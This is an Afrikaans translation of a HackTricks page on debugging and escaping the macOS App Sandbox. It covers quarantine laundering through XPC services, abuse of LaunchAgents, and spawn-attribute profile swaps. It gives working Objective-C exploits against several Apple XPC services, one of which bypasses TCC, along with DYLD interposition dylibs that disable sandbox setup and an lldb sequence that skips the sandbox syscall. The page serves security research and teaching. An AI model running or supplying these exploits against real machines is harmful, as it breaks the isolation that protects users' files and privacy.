# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>macOS-sandboksontfouting en -omseiling

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Sandbokslaaiproses

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Beeld van <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

In die vorige beeld is dit moontlik om waar te neem **hoe die sandboks gelaai sal word** wanneer ’n toepassing met die regte **`com.apple.security.app-sandbox`** uitgevoer word.

Die samesteller sal `/usr/lib/libSystem.B.dylib` aan die binêre lêer koppel.

Dan roep **`libSystem.B`** verskeie funksies totdat **`xpc_pipe_routine`** die toepassing se regte aan **`securityd`** stuur. Securityd kontroleer of die proses binne die sandboks in kwarantyn geplaas moet word en plaas dit, indien wel, in kwarantyn.\
Uiteindelik word die sandboks geaktiveer deur ’n oproep na **`__sandbox_ms`**, wat **`__mac_syscall`** oproep.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Moontlike omseilings

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Omseiling van die kwarantynkenmerk

**Lêers wat deur sandboksprosesse geskep word** kry die **kwarantynkenmerk** bygevoeg om sandboksontsnappings te voorkom: as jy ’n nuwe toepassing aflaai en probeer om dit te begin, keer die kwarantynvlag dit. Daarom, **as jy ’n lêer of vouer *sonder* die kwarantynkenmerk kan aflaai, kan jy uit die App Sandbox ontsnap** — laai net ’n `.app`-bundel af en begin dit met `open`, aangesien die nuutbeginde proses onder LaunchServices loop en nie onder jou sandboks nie.

Die betroubare manier om ’n **aflaai sonder kwarantyn** te kry, is om **’n ander proses te vra om die lêer vir jou te skep**. Soos gedokumenteer in [**A New Era of macOS Sandbox Escapes**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) deur Mickey Jin, merk die **App Sandbox** afgelaaide lêers met kwarantyn, maar **XPC-dienste wat onder die Service Sandbox loop, doen dit nie**. Verskeie XPC-dienste sonder verifikasie kan dus as ’n primitief vir “kwarantynwassery” gebruik word:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) en **CVE-2023-32414** (`ArchiveService`): pak ’n argief wat deur ’n sandboksprogram aangegee is, uit na ’n gekose ligging **sonder om die kwarantyn-xattr na die uitgepakte inhoud oor te dra** .
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): paddeurkruising in `submitSignpostDataWithConfig:` het toegelaat dat **willekeurige vouers sonder kwarantyn geskep word**, wat genoeg is om ’n volledige `.app`-bundelstruktuur buite die houer te bou.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): heg ’n DMG in kwarantyn aan **sonder om die gevolglike toestel in kwarantyn te plaas**, sodat die programme op die gemonteerde volume begin kan word.

> [!TIP]
> Uitpak **verwyder gewoonlik die uitvoertoestemmingbis**. Die oplossing wat in CVE-2023-27944 gebruik is, was om ’n **simboliese skakel** na ’n bestaande ondertekende stelselbinêre lêer (bv. `/System/Library/CoreServices/Automator Application Stub`) as die bundel se hoofuitvoerbare lêer te plaas; dit hou die bundel beginbaar sonder dat `+x` op ’n afgelaaide lêer nodig is.

> [!CAUTION]
> Die rede waarom dit werk, is dat die kontrole bepaal word deur die **vlag op die item wat begin word**: *“Wanneer ’n toepassing of ander uitvoerbare kode vanaf Finder of die GUI uitgevoer word, kontroleer macOS sy kwarantynvlag voordat dit gelaai word”*, en eers dan *“word dit aan Gatekeeper oorhandig vir volledige sekuriteitskontroles vir die ‘eerste uitvoering’”* ([Verduideliking: Kwarantyn](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Geen vlag op die bundel wat jy begin nie beteken geen Gatekeeper-kontrole nie — dit is presies die primitief wat die CVE’s hierbo bied.<sup>[[5]](#references)</sup>
>
> Let daarop dat indien ’n `.app`-bundel reeds gemagtig is om te loop (dit het ’n kwarantyn-xattr met die vlag “gemagtig om te loop” aan), jy dit ook kan misbruik... behalwe dat jy nou nie binne **`.app`** -bundels kan skryf tensy jy sekere bevoorregte TCC-toestemmings het nie (wat jy nie binne ’n sandboks sal hê nie).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Misbruik van Open-funksionaliteit

In die [**laaste voorbeelde van Word-sandboksomseiling**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) kan gesien word hoe die **`open`** -CLI-funksionaliteit misbruik kan word om die sandboks te omseil.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Opstartagente/-daemone

Selfs al is ’n toepassing **bedoel om in ’n sandboks te loop** (`com.apple.security.app-sandbox`), is dit moontlik om die sandboks te omseil as dit byvoorbeeld **vanuit ’n LaunchAgent uitgevoer word** (`~/Library/LaunchAgents`).\
Soos verduidelik in [**hierdie plasing**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818), as jy volharding wil verkry met ’n toepassing wat in ’n sandboks loop, kan jy reël dat dit outomaties as ’n LaunchAgent uitgevoer word en moontlik kwaadwillige kode via DyLib-omgewingsveranderlikes inspuit.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Misbruik van outomatiese beginliggings

As ’n proses in ’n sandboks **kan skryf** na ’n plek waar **’n toepassing wat nie in ’n sandboks loop later die binêre lêer gaan uitvoer**, kan dit **ontsnap deur bloot** die binêre lêer daar te plaas. Goeie voorbeelde van sulke liggings is `~/Library/LaunchAgents` of `/System/Library/LaunchDaemons`.

Hiervoor kan jy selfs **2 stappe** nodig hê: Laat ’n proses met ’n **minder beperkende sandboks** (`file-read*`, `file-write*`) jou kode uitvoer, wat dan werklik na ’n plek sal skryf waar dit **buite ’n sandboks uitgevoer** sal word.

Kyk na hierdie bladsy oor **outomatiese beginliggings**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Misbruik van ander prosesse

As jy vanuit die proses in die sandboks **ander prosesse kan kompromitteer** wat in minder beperkende sandkaste (of glad nie in ’n sandboks nie) loop, sal jy na hul sandkaste kan ontsnap:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Beskikbare Mach-dienste op stelsel- en gebruikersvlak

Die sandboks laat ook kommunikasie met sekere **Mach-dienste** via XPC toe, soos omskryf in die profiel `application.sb`. As jy een van hierdie dienste kan **misbruik** , kan jy moontlik **uit die sandboks ontsnap**.

Soos aangedui in [hierdie tegniese verslag](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), word die inligting oor Mach-dienste in `/System/Library/xpc/launchd.plist` gestoor. Dit is moontlik om al die Mach-dienste op stelsel- en gebruikersvlak te vind deur in daardie lêer na `<string>System</string>` en `<string>User</string>` te soek.<sup>[[4]](#references)</sup>

Verder is dit moontlik om te kontroleer of ’n Mach-diens vir ’n toepassing in ’n sandboks beskikbaar is deur `bootstrap_look_up` aan te roep:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Beskikbare PID-Mach-dienste

Hierdie Mach-dienste is aanvanklik misbruik om [in hierdie tegniese verslag uit die sandboks te ontsnap](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). Destyds was **al die XPC-dienste wat deur ’n toepassing en sy raamwerk benodig word** , sigbaar in die toepassing se PID-domein (dit is Mach-dienste met `ServiceType` as `Application`).<sup>[[4]](#references)</sup>

Om **’n XPC-diens in ’n PID-domein te kontak**, hoef jy dit net binne die toepassing te registreer met ’n reël soos:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Verder is dit moontlik om al die Mach-dienste van **toepassings** te vind deur in `System/Library/xpc/launchd.plist` na `<string>Application</string>` te soek.

Nog ’n manier om geldige XPC-dienste te vind, is om die dienste hier na te gaan:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

Verskeie voorbeelde van die misbruik van hierdie tegniek is in die [**oorspronklike tegniese verslag**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) te vind; die volgende is egter ’n paar opgesomde voorbeelde.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Hierdie diens laat elke XPC-verbinding toe deur altyd `YES` terug te gee, en die metode `runTask:arguments:withReply:` voer ’n arbitrêre opdrag met arbitrêre parameters uit.

Die uitbuiting was «so eenvoudig soos»:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Hierdie XPC-diens het elke kliënt toegelaat deur altyd `YES` terug te gee, en die metode `createZipAtPath:hourThreshold:withReply:` het die pad na ’n vouer aanvaar en dit in ’n ZIP-lêer saamgepers.

Dit is dus moontlik om ’n vals programvouerstruktuur te skep, dit saam te pers en dit dan te dekomprimeer en uit te voer om uit die sandbox te ontsnap, aangesien die nuwe lêers nie die kwarantynkenmerk sal hê nie.

Die uitbuiting was:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Hierdie XPC-diens maak dit moontlik om deur die metode `extendAccessToURL:completion:` lees- en skryftoegang tot ’n arbitrêre URL aan die XPC-kliënt te gee; die metode het enige verbinding aanvaar. Omdat die XPC-diens FDA het, is dit moontlik om hierdie toestemmings te misbruik om TCC heeltemal te omseil.

Die uitbuiting was:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Statiese samestelling en dinamiese skakeling

[**Hierdie navorsing**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) het twee maniere ontdek om die sandbox te omseil. Omdat die sandbox vanuit gebruikersruimte toegepas word wanneer die **libSystem** -biblioteek gelaai word. As ’n binêre lêer kon verhoed dat dit gelaai word, sou dit nooit in die sandbox geplaas word nie:<sup>[[2]](#references)</sup>

- As die binêre lêer **heeltemal staties saamgestel** was, kon dit verhoed dat daardie biblioteek gelaai word.
- As die **binêre lêer geen biblioteke hoef te laai nie** (omdat die skakelaar ook in libSystem is), hoef dit nie libSystem te laai nie.

### <span class="translation-source-anchor" id="shellcodes"></span>Skelkodes

Let daarop dat **selfs skelkodes** in ARM64 aan `libSystem.dylib` geskakel moet word:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Beperkings wat nie geërf word nie

Soos verduidelik in die **[bonusgedeelte van hierdie skryfstuk](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** , kan ’n sandbox-beperking soos:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

omseil word deur ’n nuwe proses byvoorbeeld die volgende te laat uitvoer:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Hierdie nuwe proses sal egter natuurlik nie die ouerproses se toestemmings of voorregte erf nie.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>’n Geërfde sandbox vervang met spawn-kenmerke (ouer weergawes van macOS)

’n Gewone `posix_spawn()`-kindproses erf die sandbox van sy ouerproses. In macOS-weergawes wat voor die regstelling van Februarie 2026 gebou is, kon ’n proses in ’n sandbox eerder ’n **ingeboude profielnaam** aan die `Sandbox`-MAC-beleid deurgee met `posix_spawnattr_setmacpolicyinfo_np()`. Die kindproses het dan daardie profiel ontvang *in plaas van* die ouerproses se beperkings. Die ingeboude profiel `no-network` het steeds toegang tot die gebruiker se tuisgids toegelaat, sodat ’n kindproses soos `/bin/bash` met lêers kon werk waartoe die App Sandbox-ouerproses nie toegang gehad het nie. Dit verskil van die [LaunchServices-`open`-roete](#not-inherited-restrictions), waar ’n afsonderlike diens die proses begin. Sien [MACF-beleidspesifieke spawn-kenmerke](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input) vir die algemene invoerroete.<sup>[[7]](#references)</sup>

Om die grens op ’n **geraakte, geïsoleerde macOS-gasheer** te toets, skep ’n onskadelike kanarie in die tuisgids, buite die toepassinghouer. Laat dieselfde kindproses eers vanuit ’n ouerproses wat reeds in ’n sandbox loop, met gewone `posix_spawn()` begin en daarna met ’n Sandbox-spawnkenmerkblob wat `no-network` kies; vergelyk of die kindproses die kanarie kan lees. Die volgende kodefragment gebruik die private `sandbox_spawnattr_t`-definisie en funksieverklarings in Siguza se [voorbeeldlaaier](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec). Voeg normale foutafhandeling by wanneer jy dit in ’n toetstoepassing integreer.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

’n Suksesvolle terugkeer van `posix_spawn()` bewys nie dat daar ’n ontsnapping was nie: kontroleer die **kindproses se effektiewe lêertoegang** teenoor die basislyn vir ’n gewone kindproses. Gelapte stelsels weier ’n ingeboude profiel wat deur ’n oproeper versoek word wat reeds in ’n sandbox loop, tensy dit die private `com.apple.private.security.sandbox-spawnattrs`-regtiging het. Moenie hierdie historiese gedrag as ’n huidige omseiling beskou nie.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Regtigings

Let daarop dat selfs al kan sommige **aksies** **deur die sandbox toegelaat word** as ’n toepassing ’n spesifieke **regtiging** het, soos in:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Omseiling deur interposisie

Vir meer inligting oor **interposisie** , kyk na:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Interposeer `_libsecinit_initializer` om die sandbox te voorkom

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Interposeer `__mac_syscall` om die Sandbox te voorkom

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>Ontfout en omseil die Sandbox met lldb

Kom ons stel ’n toepassing saam wat in ’n sandbox behoort te loop:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Stel dan die toepassing saam:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Die toepassing sal probeer om die lêer **te lees** : **`~/Desktop/del.txt`**, wat die **Sandbox nie sal toelaat nie**.\
> Skep ’n lêer daar, want sodra die Sandbox omseil is, sal dit dit kan lees:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Kom ons ontfout die toepassing om te sien wanneer die Sandbox gelaai word:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Selfs wanneer die Sandbox omseil is,** sal TCC die gebruiker vra of die proses lêers vanaf die lessenaar mag lees

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Jonathan Levin - The Apple Sandbox: Deeper into the Quagmire (HITB GSEC 2016-skyfies)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha - Ontsnapping uit die Mac App Store-sandkas](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin - Die Apple-sandput: Dieper in die moeras (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin - A New Era of macOS Sandbox Escapes](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (on-gekarantyniseerde aflaaie via XPC-dienste: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [The Eclectic Light Company - Verduideliking: Kwarantyn](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety - CVE-2023-26818 (Sandbox): macOS TCC-omseiling met Telegram deur DyLib-inspuiting (Deel 2)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [Ontsnap uit die Apple-sandkas deur ’n uitvoerbare lêer te begin](https://wts.dev/posts/sandbox-spawnattrs-escape/)
